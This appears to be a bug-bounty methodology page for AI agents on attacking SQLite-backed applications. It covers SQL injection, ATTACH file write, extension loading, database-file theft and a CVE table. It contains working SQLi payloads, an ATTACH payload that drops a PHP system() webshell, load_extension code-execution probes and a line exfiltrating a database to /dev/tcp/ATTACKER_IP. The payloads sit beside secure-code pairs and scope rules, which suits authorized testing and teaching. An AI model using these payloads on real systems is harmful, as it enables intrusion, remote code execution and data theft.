---
technology: SQLite
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
family: databases
evidence: "43 writeups (see ../internal coverage ledger)"
provenance: "corpus-mined from 43 writeups in the writeup corpus + upstream-verified: sqlite.org lang_attach.html / c3ref/open.html (ATTACH + create-on-open semantics), SQLite loadext.c and docs (extension loading disabled by default; 'not authorized'; SQLITE_DBCONFIG keeps the SQL function off), sqlite.org file-format docs for sqlite_master/rootpage reach via corpus payloads. Accessed 2026-11-12. Enrichment 2026-12-03 (v1.1): expanded toward the FastAPI methodology standard (triage table, command→output blocks, VULNERABLE/SECURE code pairs, scope discipline, verified current-year CVE table, falsifiable-claims closeout). Sources consulted: sqlite.org loadext.html + c3ref/enable_load_extension.html (two-switch model, 'not authorized'), sqlite.org/schematab.html (sqlite_schema alias since 3.33.0, writable_schema), discuss.python.org extension-loading audit thread, NVD + AhnLab ASEC CVE-2025-6965 (aggregate-term integer truncation, fixed 3.50.2), CIRCL/NVD CVE-2026-11824 + CVE-2026-11822 (FTS5, fixed 3.53.2), Ubuntu USN-8565-1 + Debian tracker CVE-2026-50813/50812 (Session changeset over-read), SUSE CVE-2026-119376 (COLLATE stack exhaustion, < 3.54.0), ZAP alert 40024 + Metasploit SQLitei TimeBasedBlind (randomblob timing). Accessed 2026-12-03."
last-refresh: 2026-12-03
---

Companion page: [[sqlite|SQLite overview]] — what the engine is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# SQLite Bug Bounty Methodology

**Scope:** SQLite as the embedded backend of web applications and products — injection dialect, file-write and extension-load primitives, database-file theft, and offline analysis with the `sqlite3` CLI. **Out of scope:** the hosting application's non-SQLite bugs, network database engines (mysql/postgres/mssql units), and password-hash cracking theory (the app's own hash format governs).

**Authorization:** presume written permission. File-write phases (ATTACH webshell, extension loading) modify the target filesystem — confirm the engagement rules cover webshell drops, prefer a proof-of-write (`example.com`-named marker table) over persistent shells, and clean up created files.

## Where the money is (triage priority)

SQLite is not a service with a dozen auth bugs — it is two primitives (SQL execution inside the host app, and the database file itself) and a short, high-consequence ladder off each. Work them in this order on a fresh target.

| Priority | Class | Precondition that makes it real | Typical severity |
|---|---|---|---|
| 1 | Database-file theft (any LFI/file-read/misperm) | you can read one `*.db`/`*.sqlite3` on the host or a share | High–Critical (full user/session/config store) |
| 2 | `load_extension()` → native code execution | extension loading **enabled** on the connection (probe says `file too short`, not `not authorized`) + a readable library path | Critical (RCE) |
| 3 | ATTACH DATABASE file write → webshell | stacked statements execute **and** a writable target dir | High–Critical (RCE via web root) |
| 4 | SQLi read (UNION / blind CASE / error oracle) | user input concatenated into SQL | High (credentials, tokens in plaintext rows) |
| 5 | App opens attacker-supplied `.sqlite` file | an import/restore/preview endpoint that `connect()`s an upload | Medium–High (memory-corruption CVE surface: FTS5, Session) |
| 6 | PRAGMA / schema disclosure | any read primitive | Low–Medium (config, paths, `user_version`) |

Two sentences carry the whole document. **The file is the database and the filesystem is the security model** — there is no in-file privilege system, so one readable file is the whole store. And **SQLite's dangerous reach (ATTACH file write, `load_extension`) is a set of features, not bugs** — "patch to the latest SQLite" does not close them; the connection configuration and the app's input handling do.

## Decision tree (one screen)

1. SQL execution confirmed or suspected → Phase 2; identify the engine first (`sqlite_version()`).
2. Any file-read/copy primitive or a found `*.db`/`*.sqlite3` file → Phase 4 (theft + offline).
3. Injection + stacked statements work + writable web root → Phase 3 (ATTACH file write).
4. `load_extension('/dev/null')` errors with `file too short` (not `not authorized`) → Phase 3b (extension RCE).
5. An endpoint that opens/imports a user-supplied database file → Phase 4's "ingest sink" (memory-corruption CVE surface).
6. Source/config of a sqlite-backed app in hand → Phase 5 (find the file path, the API calls, the concatenation).

## Phase 1 — Fingerprinting the backend

**Goal:** confirm SQLite behind the app and record the version string you will put in the report; there is no wire tell, so every signal comes from behavior or leaked source.

```sql
-- UNION contexts: version answers 3.x on SQLite, errors elsewhere
' UNION SELECT sqlite_version(),2,3,4 -- -
-- error-based contexts: the SQLite error dialect is distinctive
' and load_extension(1))-- -        -- "not authorized" or similar engine error, not a driver error
```

Expected outputs that confirm the engine:

- `sqlite_version()` → a bare `3.x.y` string (e.g. `3.45.1`). MySQL/Postgres/MSSQL error on the call or return their own version banner.
- `load_extension(1)` → `not authorized` (extension loading off — the normal state) or `not an error`/type error; either way it is the SQLite message dialect, not a driver stack trace.
- Trailing-slash / path behaviors belong to the host framework, not SQLite — do not read them as an engine tell.

Wire/server tells: there is none — SQLite never listens. Infer from the stack instead: Flask/Django/Rails defaults, PHP `PDO('sqlite:...')` in leaked source, a `db.sqlite3`/`development.sqlite3`/`instance/*.db` file in a directory listing, or product data files (`grafana.db`, `gitea.db`, `bolt.db`, `pgadmin4.db`, `Duplicati-server.sqlite`-style names under a product's data directory). In API/gRPC-style apps the JSON error text after a bad query often carries the engine's message verbatim.

**Version matters only where a CVE is reachable.** `sqlite_version()` is a report artifact, not a severity driver, for the ATTACH/load_extension/theft chains (they are features). It *does* matter for the memory-corruption rows in the CVE table below — but those are reachable only when the app opens an attacker-controlled database file or runs attacker-controlled SQL (FTS5, Session, COLLATE depth). Note the version; gate CVE claims on an actual reachable sink, not on the number alone.

**Evidence to capture:** the exact request and the verbatim engine message (`not authorized`, the version string); a one-line note of *how* you concluded SQLite (UNION answer vs. error dialect vs. leaked `PDO('sqlite:')`). That message is your baseline for every blind oracle later.

## Phase 2 — Injection exploitation

**Precondition:** user input reaches SQL text (concatenation, f-string, `%`/`+` formatting). Pydantic-style type validation upstream does not help — a valid `str` is still a payload at the sink.

**2a. UNION enumeration — everything routes through sqlite_master:**

```sql
' UNION SELECT sqlite_version(),2,3,4 -- -                       -- confirm + version
' UNION SELECT name,2,3,4 FROM sqlite_master WHERE type='table' -- -
' UNION SELECT sql,2,3,4 FROM sqlite_master WHERE name='users' -- -  -- full CREATE statement = column list
' UNION SELECT group_concat(name),2,3 FROM sqlite_master WHERE type='table' -- -
```

The schema table is self-describing and needs no information-schema rights: `sql` holds each object's full `CREATE` statement, so one row hands you the column list. Since SQLite 3.33.0 the table is also reachable as `sqlite_schema` (and `sqlite_temp_schema`); `sqlite_master` remains a permanent alias, so filter-bypass attempts can swap the name if `sqlite_master` is blacklisted.

When the injectable column only renders one value and `LIMIT` is filtered, the `rootpage` walk avoids both: tables are numbered from 1 upward, so `WHERE rootpage = 1`, `= 2`, … yields names, and `SELECT sql ... WHERE rootpage = N` yields each schema without `LIMIT`/`OFFSET` keywords. This walk is the reliable pattern in filter-heavy apps.

**Decision point:** reflected output (any row content echoed) → UNION/rootpage walk. No reflected content, only true/false divergence → 2b/2c.

**2b. Blind boolean via CASE WHEN (no SLEEP in SQLite):**

```sql
' AND CASE WHEN (SUBSTR((SELECT sqlite_version()),1,1)='3') THEN 1 ELSE 0 END)-- -
```

Drive it with the usual binary-search/`length()`+`substr()` loop over `sqlite_master` then data rows. Package with sqlmap (`--dbms=sqlite`, technique flags for boolean-blind) once the dialect is confirmed by hand.

**Time-based is the last resort, and it is noisy.** SQLite has no `SLEEP()`; the only delay primitive is a heavy query — `randomblob(N)` or nested counting — wrapped in `CASE`:

```sql
' AND CASE WHEN (COND) THEN (SELECT 1 FROM (SELECT randomblob(100000000))) ELSE 1 END)-- -
```

`randomblob(100000)` is roughly 100 ms on commodity hardware; scale N to the target and **repeat each measurement 3–5 times** to clear jitter. Prefer 2c's error oracle or 2b's boolean channel whenever either works — they are deterministic. See the scope-discipline section before you turn any timing loop loose.

**2c. Error oracle via load_extension (the high-value oracle):**

```sql
' and load_extension(1))-- -
' and CASE WHEN (COND) THEN 1 ELSE load_extension(1) END)-- -
```

`load_extension(1)` with a non-string argument raises an engine error on every evaluation; wrapping it as the ELSE branch of `CASE WHEN` converts any boolean condition into error/no-error — much faster than content-based blind. Upstream ground truth: extension loading is disabled by default at the C level and the SQL function returns `not authorized` when off — that error still distinguishes true from false, because the argument/authorization check fires on every evaluation. (The same primitive used with a valid path is Phase 3b.)

**2d. Write-adjacent SQL worth trying:** `PRAGMA` reads leak configuration — `PRAGMA page_size`, `PRAGMA journal_mode` (tells you whether to grab `-wal` sidecars later), `PRAGMA user_version`, `PRAGMA database_list` (attached DB file paths on disk), `PRAGMA function_list`/`PRAGMA module_list` (is FTS5 compiled in — relevant to the CVE table). `ATTACH` is covered next. Stacked statements (`x'; ...`) work only when the driver allows multi-statement execution — **test explicitly**: Python's `sqlite3` refuses multiple statements through `execute()` but runs them through `executescript()`; several PHP/Python wrappers refuse stacking entirely. Whether stacking works decides whether Phase 3's ATTACH write is even possible.

**2e. Code pair — the injection sink itself:**

```python
# VULNERABLE — user value concatenated into SQL text
cur.execute("SELECT * FROM users WHERE name = '%s'" % name)        # also + and f-strings
cur.executescript(f"UPDATE prefs SET v='{val}' WHERE k='{key}'")   # executescript ALSO enables stacked statements → Phase 3

# SECURE — bound parameter; the value never becomes SQL structure
cur.execute("SELECT * FROM users WHERE name = ?", (name,))
```

```php
// VULNERABLE — PDO string interpolation
$db->query("SELECT * FROM users WHERE name = '$name'");

// SECURE — prepared statement with a bound placeholder
$stmt = $db->prepare("SELECT * FROM users WHERE name = :n");
$stmt->execute([':n' => $name]);
```

Binding fixes values; it does **not** fix structure. Dynamic `ORDER BY`/column/table names cannot be bound, so a sort/column parameter spliced into the query is injectable even in an otherwise-parameterized codebase — map those to a developer-owned allowlist, never to the raw request value.

**Evidence to capture (Phase 2):** the single confirming request/response pair per technique (UNION row, true-vs-false boolean divergence, or error-vs-no-error), the extracted schema (`sqlite_master.sql` for the target table), and a handful of representative looted rows — never the whole table. Report the oracle you used so the triager can reproduce with one request.

## Phase 3 — From SQL to filesystem

**3a. ATTACH DATABASE file write (webshell pattern):**

```sql
x');ATTACH DATABASE '/var/www/example.com/app/shell.php' AS lol;
CREATE TABLE lol.pwn (z TEXT);
INSERT INTO lol.pwn VALUES ('<?php system($_GET["c"]); ?>');-- -
```

Preconditions, in order of usual failure: stacked statements must execute (the injection point must allow `;`-separated statements — see 2d; without it this phase is impossible); the app user must be able to create the target path (web root, `/tmp`, its own data dir); the target file must not already exist (an existing non-database file makes the ATTACH fail — pick a fresh name). The attached filename follows `sqlite3_open()` semantics — opened read-write, created if missing. The written file begins with the `SQLite format 3` magic header; interpreters skip those bytes and execute the row payload, so the row content is the shell. Inside stacked-SQLi the whole thing rides one URL-encoded payload; the technique also appears in application code paths where user input reaches an `ATTACH` (a web app assembling an `ATTACH` path from a request parameter writes attacker-named database files wherever the app user can write).

```python
# VULNERABLE — request value becomes a database path; ATTACH creates it read-write
name = request.args["backup"]
con.execute(f"ATTACH DATABASE '/var/backups/{name}' AS b")   # name = ../../var/www/example.com/x.php → arbitrary file write

# SECURE — fixed server-owned path, no user component in the filename
con.execute("ATTACH DATABASE ? AS b", (SERVER_OWNED_BACKUP_PATH,))
```

**Decision point:** ATTACH succeeds but the file never appears in the web root → the app user cannot write there; retry `/tmp` or the app's own data dir, which still proves the primitive even when it is not a shell. ATTACH errors `unable to open database file` → path not creatable (permissions) or the name already exists non-empty.

**Evidence / cleanup:** name the created file explicitly in the report, prove write with a single `example.com`-named marker (`GET /shell.php?c=id` returning `uid=...`, or just the marker file's presence), then **delete the file**. Do not leave a live `system()` shell in place past the proof; a benign marker table in a `/tmp` file is the lowest-footprint proof-of-write.

**3b. load_extension() → native code execution:**

```sql
-- probe first: 'not authorized' = disabled (stop); 'file too short'/'unable to open' = ENABLED (continue)
SELECT load_extension('/dev/null');
-- real attempt: library reachable by the app process; entry point must match the filename
SELECT load_extension('./pwn','sqlite3_pwn_init');   -- or name the file so the default entry matches
```

The probe is the whole decision: `not authorized` means the SQL function is off (the intended safe state — **stop, this is not a finding**); `file too short` / `unable to open the shared library` means loading is **enabled** and you reached the loader — a misconfiguration, continue. Upstream ground truth for why the two outcomes differ: `sqlite3_enable_load_extension()` toggles *both* the C API and the SQL `load_extension()` function together, while the newer `SQLITE_DBCONFIG_ENABLE_LOAD_EXTENSION` enables only the C API and deliberately leaves the SQL function returning `not authorized` — that split exists precisely so SQL injection cannot reach extension loading. An enabled SQL function means the app called `enable_load_extension(True)` (or the language binding's equivalent) on the connection.

```python
# VULNERABLE — SQL-reachable extension loading left enabled on the connection
con = sqlite3.connect(db)
con.enable_load_extension(True)        # enables the SQL load_extension() too → injection can load native code

# SECURE — leave it disabled (default). If a trusted extension is genuinely required,
# load it from C via SQLITE_DBCONFIG_ENABLE_LOAD_EXTENSION so the SQL function stays 'not authorized'.
con = sqlite3.connect(db)              # extension loading off by default
```

The entry-point convention: an extension exports `sqlite3_<basename>_init` (or the generic `sqlite3_extension_init`), so a shared object named `pwn.so` exports `sqlite3_pwn_init` unless the second argument overrides the lookup. Delivery needs any path the app process can read (upload feature, SMB/NFS mount, `/tmp` + a local-file read). This chain is rare but decisive: it is RCE, not just file write.

**Evidence:** capture the probe response that distinguished enabled-from-disabled (`file too short` vs `not authorized`) — that one line *is* the misconfiguration proof. Demonstrate code execution with a benign payload (a marker file write or a single callback to a canary you control), not a reverse shell, unless the rules of engagement explicitly permit one.

## Phase 4 — Database-file theft and offline analysis

**Precondition:** any read/copy primitive on the host (LFI, path traversal, a world-readable product data dir, a backup on a share). This is priority 1 because it needs no SQL execution at all — the file is the entire store.

Find and copy:

```bash
find / -name '*.db' -o -name '*.sqlite3' -o -name '*.sqlite' 2>/dev/null
ls -la <appdir>/instance/ <appdir>/db/ <productdata>/            # -wal/-shm sidecars too
scp user@198.51.100.10:/opt/product/data/product.db .            # or: nc listener, or: cat db > /dev/tcp/ATTACKER_IP/4444
```

Confirm and open (never trust the extension — check magic):

```bash
file loot.db                 # "SQLite 3.x database, last written using SQLite version ..."
sqlite3 -readonly loot.db    # open evidence read-only so you never mutate what you may return to
# then: .tables  →  .schema users  →  .mode line  →  .headers on  →  SELECT * FROM users;
sqlite3 loot.db '.dump'      # full text export, greppable
```

Expected confirmation: `file` prints `SQLite 3.x database, last written using SQLite version 30XXXXX` — the embedded writer version is a bonus datapoint for the report. A file whose magic is *not* `SQLite format 3\000` is not a SQLite database no matter its extension; stop and re-identify.

**WAL sidecars decide completeness.** When the app runs WAL mode (`PRAGMA journal_mode` returned `wal`, or you see `-wal`/`-shm` siblings), the newest committed rows may live in the write-ahead log and not yet in the main file. A copy of the `.db` alone can be stale or missing the exact records you want — re-copy `loot.db`, `loot.db-wal`, and `loot.db-shm` together, then open the set. If the file is a truncated carve or corrupt, `sqlite3 loot.db '.recover'` reconstructs what it can, and a plain `strings loot.db` still yields the plaintext rows of a damaged file.

Loot order inside an unknown database: table list (`sqlite_master`) → `users`/`accounts`/`members` rows (hashes, emails, roles) → session/token tables → product config tables (API keys, SMTP creds, embedded product secrets). Application hashes inside the file crack per their own format (bcrypt etc.) — everything else is usually plaintext.

**The ingest sink (the current-year CVE surface).** The reverse direction is a sink: an endpoint that *opens a user-supplied database file* — import/restore, "open workspace", a sync or preview feature — hands the engine attacker-controlled bytes. A crafted file reaching the FTS5 or Session parsers triggers the memory-corruption CVEs below; the finding is the unauthenticated-parse, gated on the deployed `sqlite_version()` and whether the dangerous module is compiled in (`PRAGMA module_list`).

```python
# VULNERABLE — app opens an uploaded .sqlite in-process and queries it
path = save_upload(request.files["db"])
con = sqlite3.connect(path); con.execute("SELECT * FROM data")   # crafted file → FTS5/Session CVE parsed in-process

# SECURE — do not open untrusted database files in-process. If unavoidable:
#   parse out-of-process in a resource-limited sandbox, on a patched engine,
#   with FTS5/Session not compiled in, and treat the result as untrusted input.
```

**Evidence:** a stolen database is a data breach on its own — list the **row classes** recovered (credential count, session tokens, API keys), redact the values, and never exfiltrate more rows than the proof needs. For the ingest sink, a crafted file that crashes or hangs the worker on a single upload is the PoC; do not fuzz for new memory-corruption bugs on a production target (see scope discipline).

## Phase 5 — Source review of sqlite-backed apps

Markers to grep once you can read application source or config:

- PHP: `new PDO('sqlite:` / `new SQLite3(` / `SQLite3::` — note which driver (multi-statement behavior decides Phase 3).
- Python: `sqlite3.connect(` — check `.execute()` calls with `%`/`+`/f-string formatting (injection), `.executescript(` (stacked statements enabled → ATTACH write possible), and `enable_load_extension(` (Phase 3b precondition — if it is `True`, load_extension RCE is live).
- Path/config: `DB_PATH=`, `SQLALCHEMY_DATABASE_URI=sqlite:///`, `database:` blocks naming `storage/development.sqlite3`-style paths — the file to steal in Phase 4.
- Ingest sinks: `connect(`/`attach`/`open` calls whose path argument is a request parameter, an upload temp path, or a URL download — the Phase 4 "ingest sink" and ATTACH-write code paths.
- The DB filename in source beats guessing: instance dirs, `/var/db/`, product data dirs.

The gap between what the source does and what the deployment ships is where findings hide: a `requirements.txt` pinning a patched SQLite says nothing about the wheel actually baked into the container image — audit the deployed engine (`sqlite_version()` on the live target), not the repo pin.

## Noise and scope discipline — what NOT to do at volume

SQLite's decisive techniques are single-request and quiet; the ways to get this wrong are loud or destructive.

- **Do not leave live shells.** ATTACH webshells and load_extension payloads are write/execute primitives — prove with a benign `example.com`-named marker and delete it. A persistent `system($_GET)` shell left on the target is an unacceptable footprint and often out of scope even when webshell drops are permitted.
- **Do not fuzz for memory corruption on production.** The FTS5/Session/COLLATE CVEs are found by fuzzing crafted database files; against a live target you *test a known advisory with one crafted file*, you do not run a fuzzing campaign. A hang or crash is enough PoC — stop there, do not try to weaponize a heap overflow on someone's server.
- **Time-based blind is a last resort.** `randomblob`-driven delays load the worker and are indistinguishable from an availability test at scale. Use the error oracle (2c) or boolean channel (2b) first; if you must time, keep N modest, serialize requests, and never parallelize into a flood.
- **Do not `find /` or exfiltrate whole tables reflexively.** Scope the search to the app's data dirs; copy the schema and representative rows for proof, not the entire credential store. A database dump is a breach — size the evidence to the finding.
- **Do not treat a current SQLite version as a finding, or an old one as one.** ATTACH/load_extension are features at every version; the memory-corruption CVEs need a reachable crafted-file or crafted-SQL sink. No sink, no report.

## Known CVE quick table (verified)

Most SQLite CVEs are memory-corruption reachable **only** by processing an attacker-controlled database file or running attacker-controlled SQL — exactly the two sinks this methodology hunts (Phase 4 ingest, Phase 2 injection). For a parameterized app that never opens foreign database files, none of these apply; the chains that pay out there are the feature-primitives (ATTACH, load_extension), which carry no CVE. Gate every row on a real sink and the deployed `sqlite_version()`.

| CVE | Component | Problem (attacker view) | Fixed in |
|---|---|---|---|
| CVE-2026-11824 | FTS5 extension | Heap buffer overflow reached through a crafted database file / FTS5 content — the headline 2026 ingest-sink bug (CVSS 7.8–8.5) | 3.53.2 |
| CVE-2026-11822 | FTS5 extension | Memory corruption in the same FTS5 class, crafted-input reachable | 3.53.2 |
| CVE-2026-50813 / 50812 | Session extension | Buffer over-read merging/concatenating a crafted changeset (`sqlite3changeset_concat`/changegroup) — hits apps that ingest session changesets (Medium ~6.1) | post-3.53.1 (trunk 869a51ae84df) |
| CVE-2026-119376 | Core parser | Stack exhaustion: chained `COLLATE` postfix operators bypass `SQLITE_LIMIT_EXPR_DEPTH` — a DoS reachable from attacker-controlled SQL | 3.54.0 |
| CVE-2026-51300 | Core (expr parsing) | Use-after-free in expression parsing / memory management on crafted SQL | see vendor advisory |
| CVE-2025-6965 | Core (aggregates) | Integer truncation: aggregate terms can exceed available columns → memory corruption on attacker-influenced queries (Google-reported; CVSS High; PoC public, not confirmed exploited in the wild) | 3.50.2 |

One line of older context, because it still governs the primitives: CVE-2023-7104 (SQLite `sessionReadRecord` buffer overflow, < 3.43.0) is the same ingest-sink shape as the 2026 Session rows — the lesson is durable, the exact version is not. Distribution package numbers lag upstream (Debian/Ubuntu/Alpine backport fixes into older trees), so match the fix against your target's **distro advisory**, not the upstream release number alone.

## Disclosure notes

- Separate the three impact classes: read (UNION/blind), file write (ATTACH), code execution (enabled load_extension) — plus the ingest-sink memory-corruption class. Report each with its precondition (stacked statements, writable dir, enabled extension loading, an endpoint that opens foreign database files) — an undifferentiated "SQLi: critical" is wrong when the engine cannot write and extension loading is off.
- ATTACH chains: name the created file explicitly and remove it after proof.
- A stolen database file is a data breach on its own — list the row classes recovered (credentials, sessions, tokens), not just "database dumped".
- Version claims: `sqlite_version()` output belongs in the report; SQLite the library being current does NOT patch ATTACH/load_extension — they are features, so "vulnerable version" framing is wrong for those chains. It *is* correct framing for the CVE-table rows — but only once you have named the sink that reaches them.
- Memory-corruption findings from the ingest sink: report the crash/hang on a single crafted file with the deployed version string; frame impact as "unauthenticated parse of attacker-controlled database files on engine version X, which carries CVE-YYYY-NNNNN", not as a claimed RCE you did not demonstrate.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. A claim you attacked hard and could not break is evidence; a ticked checklist is not. For each, record the method, the payload, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| User input reaches SQL as structure, not just as a bound value | every injection probe returns the same result as the baseline; dynamic sort/column maps to an allowlist (2e) |
| The engine can be made to write a file | ATTACH is unreachable (no stacked statements) or every writable-path attempt fails (Phase 3a) |
| Extension loading is reachable from SQL | `load_extension('/dev/null')` returns `not authorized` on every connection tested (Phase 3b) |
| A database file is readable by an attacker-reachable principal | no `*.db`/`*.sqlite3` is reachable via LFI, misperm, or a share you can touch (Phase 4) |
| The app parses attacker-controlled database files in-process | no import/restore/preview/sync endpoint opens an uploaded or fetched database file (Phase 4 ingest sink) |
| A single request can degrade availability | the error/boolean oracle suffices; no timing or crafted-file probe is needed to extract data (2b/2c, scope discipline) |

The claim you can rarely close from outside: whether the deployed engine is actually patched against the CVE-table rows when you have no source and no ingest sink to exercise. Name it as "deployed `sqlite_version()` = X; CVE surface reachable only via sink Y, which was not present/observed" rather than asserting the engine is safe.

## Appendix A — Tool mapping (prose)

- **sqlite3 CLI** — offline looting (`.tables`, `.schema`, `.dump`, `.mode`, `.recover`), stacked-query testing, `-readonly` for evidence-safe opening.
- **sqlmap** — automated extraction once the dialect is confirmed; force `--dbms=sqlite` and expect boolean/error techniques (no time-based SLEEP).
- **DB Browser for SQLite / sqlitebrowser** — GUI inspection of exfiltrated files; same reads as the CLI with a visual schema tree.
- **file / strings** — magic-byte confirmation and plaintext row carving from damaged or partial files.
- **nc, scp, Bash /dev/tcp** — database exfiltration transports once a foothold exists.
- **curl / Burp Suite** — driving the injection points in Phase 2.

## References

- SQLite — Loading extensions (disabled by default; entry-point convention) — https://www.sqlite.org/loadext.html
- SQLite — `sqlite3_enable_load_extension()` / `SQLITE_DBCONFIG_ENABLE_LOAD_EXTENSION` (the two-switch model; SQL function stays `not authorized`) — https://www.sqlite.org/c3ref/enable_load_extension.html
- SQLite — The schema table (`sqlite_schema` alias since 3.33.0, legacy names, `writable_schema`) — https://www.sqlite.org/schematab.html
- SQLite — ATTACH DATABASE semantics (read-write, create-if-missing) — https://www.sqlite.org/lang_attach.html
- Python `discuss.python.org` — "Should we audit enabling loading of sqlite3 extensions?" (`enable_load_extension` enables the SQL function; injection rationale) — https://discuss.python.org/t/should-we-audit-enabling-loading-of-sqlite3-extensions-shared-libraries/8124
- NVD — CVE-2025-6965 (aggregate-term integer truncation / memory corruption; fixed 3.50.2) — https://nvd.nist.gov/vuln/detail/CVE-2025-6965
- AhnLab ASEC — SQLite Security Update Advisory (CVE-2025-6965) — https://asec.ahnlab.com/en/89125/
- CIRCL GCVE — CVE-2026-11824 (FTS5 heap buffer overflow; fixed 3.53.2) — https://cve.circl.lu/cve/CVE-2026-11824
- CIRCL GCVE — CVE-2026-11822 (FTS5 memory corruption; fixed 3.53.2) — https://cve.circl.lu/cve/CVE-2026-11822
- Ubuntu — USN-8565-1: SQLite vulnerabilities (Session extension changeset over-read) — https://ubuntu.com/security/notices/USN-8565-1
- Debian security tracker — CVE-2026-50813 (Session changeset concat/merge over-read) — https://security-tracker.debian.org/tracker/CVE-2026-50813
- SUSE — CVE-2026-119376 (COLLATE postfix chaining bypasses `SQLITE_LIMIT_EXPR_DEPTH`; < 3.54.0) — https://www.suse.com/security/cve/CVE-2026-119376
- OWASP WSTG / ZAP alert 40024 — SQLite time-based blind via `randomblob` (timing magnitudes) — https://www.zaproxy.org/docs/alerts/40024-2/
- Metasploit — `Msf::Exploit::SQLi::SQLitei::TimeBasedBlind` (randomblob true/false delay comparison) — https://docs.metasploit.com/api/Msf/Exploit/SQLi/SQLitei/TimeBasedBlind.html
